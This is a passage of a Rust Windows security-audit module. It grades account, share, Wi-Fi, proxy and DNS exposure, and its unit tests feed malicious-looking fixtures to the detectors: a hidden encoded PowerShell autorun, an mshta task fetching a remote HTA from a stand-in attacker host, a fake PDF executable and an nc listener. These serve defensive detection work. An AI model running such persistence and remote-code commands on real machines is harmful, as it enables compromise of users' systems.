        out.push(Finding::new(Level::High, tr("Comptes sans mot de passe obligatoire", "Accounts without a required password"), &tf!("Compte(s) actif(s) pouvant s'ouvrir sans mot de passe : {}.", "Active account(s) that can sign in without a password: {}.", nopwd.join(", ")), tr("PowerShell (administrateur) : Set-LocalUser -Name <compte> -PasswordNeverExpires $false, puis définissez un mot de passe (net user <compte> *).", "PowerShell (administrator): Set-LocalUser -Name <account> -PasswordNeverExpires $false, then set a password (net user <account> *).")));
    }
    let never: Vec<&str> = all(v, "pwdnever").iter().filter_map(|f| f.first().copied()).collect();
    if !never.is_empty() {
        out.push(Finding::new(Level::Low, tr("Mots de passe qui n'expirent jamais", "Passwords that never expire"), &tf!("Compte(s) : {}. Un mot de passe volé reste valable indéfiniment.", "Account(s): {}. A stolen password stays valid indefinitely.", never.join(", ")), tr("Choisissez un mot de passe long et unique, et changez-le si vous avez un doute. Sur un poste personnel, l'expiration n'est pas indispensable.", "Choose a long, unique password, and change it if you have any doubt. On a personal computer, expiry is not essential.")));
    }
}

/// Constats sur l'exposition au réseau : dossiers partagés, partages ouverts en écriture, Wi-Fi mémorisés ouverts ou en WEP, proxy automatique.
fn exposure(v: &Lines, out: &mut Vec<Finding>) {
    let shares = all(v, "share");
    if !shares.is_empty() {
        let open: Vec<String> = shares.iter().filter(|f| f.get(2).is_some_and(|c| *c != "0")).map(|f| f[0].to_string()).collect();
        let names: Vec<String> = shares.iter().map(|f| format!("{} ({})", f[0], f.get(1).copied().unwrap_or(""))).collect();
        out.push(if open.is_empty() {
            Finding::new(Level::Low, tr("Dossiers partagés sur le réseau", "Folders shared on the network"), &tf!("{} partage(s) : {}.", "{} share(s): {}.", shares.len(), list(&names, 4)), tr("Vérifiez qu'ils sont voulus (clic droit sur le dossier > Propriétés > Partage), et retirez ceux qui ne servent plus.", "Check that they are intended (right-click the folder > Properties > Sharing), and remove those that are no longer needed."))
        } else {
            Finding::new(Level::High, tr("Partages ouverts à tout le monde en écriture", "Shares open to everyone for writing"), &tf!("Contrôle total accordé à « Tout le monde » sur : {}. N'importe qui du réseau peut y déposer ou effacer des fichiers.", "Full control granted to “Everyone” on: {}. Anyone on the network can drop or delete files there.", open.join(", ")), tr("Propriétés du dossier > Partage avancé > Autorisations : retirez « Tout le monde » ou limitez-le à la lecture.", "Folder properties > Advanced Sharing > Permissions: remove “Everyone” or limit it to read."))
        });
    } else if one(v, "smartscreen").is_some() {
        out.push(Finding::ok(tr("Dossiers partagés sur le réseau", "Folders shared on the network"), tr("Aucun partage utilisateur.", "No user share.")));
    }
    let listen: Vec<(u16, String)> = all(v, "listen").iter().filter_map(|f| Some((f.first()?.parse().ok()?, f.get(1).copied().unwrap_or("?").to_string()))).collect();
    out.extend(network::listeners_finding(&listen));
    // Wi-Fi
    let mut wep = Vec::new();
    let mut open = Vec::new();
    for f in all(v, "wifi") {
        let text = lower(&f[1..].join("|"));
        let has_word = |w: &str| text.split(|c: char| !c.is_alphanumeric()).any(|t| t == w);
        if has_word("wep") {
            wep.push(f[0].to_string());
        } else if (has_word("open") || has_word("ouvert") || has_word("ouverte") || has_word("aperto")) && !has_word("wpa2") && !has_word("wpa3") && !has_word("wpa") {
            open.push(f[0].to_string());
        }
    }
    if !wep.is_empty() {
        out.push(Finding::new(Level::High, tr("Wi-Fi mémorisé en WEP", "Remembered Wi-Fi using WEP"), &tf!("Réseau(x) utilisant le chiffrement WEP, cassable en quelques minutes : {}.", "Network(s) using WEP encryption, which can be cracked in a few minutes: {}.", wep.join(", ")), tr("Passez le routeur en WPA2 ou WPA3, puis supprimez ce profil : netsh wlan delete profile name=\"<réseau>\".", "Switch the router to WPA2 or WPA3, then delete this profile: netsh wlan delete profile name=\"<network>\".")));
    }
    if !open.is_empty() {
        out.push(Finding::new(Level::Medium, tr("Wi-Fi ouverts mémorisés", "Remembered open Wi-Fi networks"), &tf!("Windows se reconnecte automatiquement à des réseaux sans mot de passe : {}. Un pirate peut en créer un du même nom.", "Windows reconnects automatically to networks without a password: {}. An attacker can create one with the same name.", list(&open, 5)), tr("Supprimez ces profils : netsh wlan delete profile name=\"<réseau>\" et désactivez la connexion automatique.", "Delete these profiles: netsh wlan delete profile name=\"<network>\" and turn off automatic connection.")));
    }
    // Proxy
    let proxy_on = one(v, "proxy.on") == Some("1") && one(v, "proxy.server").is_some();
    if proxy_on || one(v, "proxy.pac").is_some() {
        let what = one(v, "proxy.server").or(one(v, "proxy.pac")).unwrap_or("");
        out.push(Finding::new(Level::Medium, tr("Proxy ou script de configuration automatique", "Proxy or automatic configuration script"), &tf!("Le trafic web passe par : {what}. Légitime en entreprise, mais c'est aussi un moyen d'espionner ou de rediriger la navigation.", "Web traffic goes through: {what}. Legitimate in a company, but it is also a way to spy on or redirect browsing."), tr("Si vous n'avez pas de proxy d'entreprise : Paramètres > Réseau et Internet > Proxy > désactivez « Utiliser un serveur proxy » et « Détecter automatiquement » le script.", "If you have no company proxy: Settings > Network & internet > Proxy > turn off “Use a proxy server” and “Automatically detect” the script.")));
    } else if one(v, "smartscreen").is_some() {
        out.push(Finding::ok(tr("Proxy", "Proxy"), tr("Aucun proxy configuré.", "No proxy configured.")));
    }
    let dns: Vec<String> = all(v, "dns").iter().flat_map(|f| f.get(1).copied().unwrap_or("").split(',').map(|s| s.trim().to_string()).collect::<Vec<_>>()).filter(|s| !s.is_empty()).collect();
    if !dns.is_empty() {
        out.push(network::dns_finding(&dns));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(text: &str) -> Vec<Finding> {
        evaluate(&parse(text))
    }

    fn find<'a>(f: &'a [Finding], title: &str) -> &'a Finding {
        f.iter().find(|x| x.title.starts_with(title)).unwrap_or_else(|| panic!("{title} : {:?}", f.iter().map(|x| &x.title).collect::<Vec<_>>()))
    }

    #[test]
    fn hardening_gaps_are_graded() {
        let f = run("smartscreen=Off\nlsa.ppl=0\nwdigest=1\ncredguard=0\noffice.vba.Word=1\noffice.vba.Excel=2\npsv2=Enabled\nsmb.sign=False\nllmnr=default\nnetbios.on=2\neventlog=Stopped\n");
        assert_eq!(find(&f, "SmartScreen").level, Level::Medium);
        assert_eq!(find(&f, "Protection de l'autorité").level, Level::Medium);
        assert_eq!(find(&f, "WDigest").level, Level::Critical);
        assert_eq!(find(&f, "Credential Guard").level, Level::Low);
        assert_eq!(find(&f, "Macros Word").level, Level::High);
        assert_eq!(find(&f, "Macros Excel").level, Level::Ok);
        assert_eq!(find(&f, "PowerShell 2.0").level, Level::Medium);
        assert_eq!(find(&f, "Signature SMB").level, Level::Medium);
        assert_eq!(find(&f, "LLMNR").level, Level::Low);
        assert_eq!(find(&f, "NetBIOS").level, Level::Low);
        assert_eq!(find(&f, "Journal des événements").level, Level::High);
    }

    #[test]
    fn hardened_machine_is_conform_and_missing_values_are_unverified() {
        let f = run("smartscreen=Warn\nlsa.ppl=1\nwdigest=0\ncredguard=1\npsv2=Disabled\nps.sbl=1\nsmb.sign=True\nllmnr=0\nnetbios.on=0\neventlog=Running\n");
        for t in ["SmartScreen", "Protection de l'autorité", "WDigest", "Credential Guard", "PowerShell 2.0", "Journalisation", "Signature SMB", "LLMNR", "NetBIOS", "Journal des"] {
            assert_eq!(find(&f, t).level, Level::Ok, "{t}");
        }
        let empty = run("");
        assert_eq!(find(&empty, "SmartScreen").level, Level::Unknown);
        assert_eq!(find(&empty, "PowerShell 2.0").level, Level::Unknown);
    }

    #[test]
    fn suspicious_persistence_is_found_and_normal_entries_are_not() {
        let f = run("autorun=HKLM:|OneDrive|\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background\nautorun=HKCU:|Updater|powershell -w hidden -enc JAB4AA==\nautorun=HKCU:|Helper|C:\\Users\\eliot\\AppData\\Local\\Temp\\x7f.exe\ntask=\\Backup|C:\\Program Files\\Backup\\b.exe\ntask=\\Maj|mshta.exe http://evil.example/a.hta\nservice=Spooler|C:\\Windows\\System32\\spoolsv.exe|Auto|Running\nservice=Svc1|C:\\Users\\Public\\svc.exe|Auto|Running\n");
        let boot = find(&f, "Programmes suspects lancés au démarrage");
        assert_eq!(boot.level, Level::High);
        assert!(boot.detail.contains("Updater") && boot.detail.contains("Helper") && !boot.detail.contains("OneDrive"));
        let task = find(&f, "Tâches planifiées suspectes");
        assert!(task.detail.contains("Maj") && !task.detail.contains("Backup"));
        assert!(find(&f, "Services dans des emplacements douteux").detail.contains("Svc1"));
        let ok = run("autorun=HKLM:|OneDrive|\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\"\n");
        assert_eq!(find(&ok, "Programmes lancés au démarrage").level, Level::Ok);
    }

    #[test]
    fn odd_folders_defender_exclusions_and_wmi() {
        let f = run("odd=C:\\Users\\eliot\\AppData\\Local\\Temp\\facture.pdf.exe|1000\nexcl=C:\\Users\\eliot\\Downloads\nexcl=C:\\Outils\nwmi=CommandLineEventConsumer|Updater\n");
        assert_eq!(find(&f, "Programmes dans des dossiers inhabituels").level, Level::High);
        let d = find(&f, "Exclusions de l'antivirus dangereuses");
        assert!(d.detail.contains("Downloads"));
        assert_eq!(find(&f, "Abonnements WMI").level, Level::High);
        let mild = run("excl=C:\\Outils\n");
        assert_eq!(find(&mild, "Exclusions de l'antivirus").level, Level::Low);
    }

    #[test]
    fn extensions_accounts_and_network_exposure() {
        let f = run("ext=Chrome|abc|Super Offre|<all_urls>,cookies,webRequest\next=Chrome|def|Dark mode|storage\nadmin=PC\\eliot|User|Local\nadmin=PC\\bob|User|Local\nadmin=PC\\Administrateur|User|Local\nnopwd=bob\npwdnever=eliot\nshare=Docs|C:\\Docs|1\nlisten=445|System\nlisten=9999|nc\nwifi=Cafe|Authentification : WEP\nwifi=Gare|Authentification : Ouvert\nwifi=Maison|Authentification : WPA2-Personnel\nproxy.on=1\nproxy.server=10.9.9.9:3128\ndns=Ethernet|185.1.2.3\n");
        assert!(find(&f, "Extensions de navigateur très permissives").detail.contains("Super Offre"));
        assert_eq!(find(&f, "Nombreux administrateurs").level, Level::Medium);
        assert_eq!(find(&f, "Comptes sans mot de passe obligatoire").level, Level::High);
        assert_eq!(find(&f, "Mots de passe qui n'expirent").level, Level::Low);
        assert_eq!(find(&f, "Partages ouverts").level, Level::High);
        assert!(find(&f, "Programmes joignables").detail.contains("nc (port 9999)"));
        let wep = find(&f, "Wi-Fi mémorisé en WEP");
        assert!(wep.detail.contains("Cafe") && !wep.detail.contains("Maison"));
        let open = find(&f, "Wi-Fi ouverts");
        assert!(open.detail.contains("Gare") && !open.detail.contains("Maison"));
        assert_eq!(find(&f, "Proxy").level, Level::Medium);
        assert_eq!(find(&f, "Serveur DNS inhabituel").level, Level::Medium);
    }

    #[test]
    fn every_problem_has_a_fix() {
        let f = run("smartscreen=Off\nlsa.ppl=0\nwdigest=1\ncredguard=0\noffice.vba.Word=1\npsv2=Enabled\nsmb.sign=False\nllmnr=default\nnetbios.on=1\neventlog=Stopped\nautorun=HKCU:|U|powershell -enc AA\ntask=\\T|mshta http://x\nservice=S|C:\\Users\\Public\\s.exe|Auto|Running\nodd=C:\\Users\\a\\AppData\\Local\\Temp\\a.pdf.exe|1\nexcl=C:\\Users\\a\nwmi=C|N\next=Chrome|a|X|<all_urls>,cookies,tabs\nadmin=a|U|L\nadmin=b|U|L\nadmin=c|U|L\nnopwd=a\npwdnever=a\nshare=D|C:\\D|1\nlisten=1|x\nwifi=A|WEP\nwifi=B|Open\nproxy.on=1\nproxy.server=1.2.3.4:80\ndns=E|185.1.1.1\n");
        for x in f.iter().filter(|x| x.level < Level::Ok) {
            assert!(!x.fix.is_empty() && !x.detail.is_empty(), "{}", x.title);
        }
    }

    #[test]
    fn missing_powershell_is_reported() {
        use super::super::host::FakeHost;
        let f = checks(&FakeHost::windows(&[]));
        assert_eq!((f.len(), f[0].level), (1, Level::Unknown));
    }
}
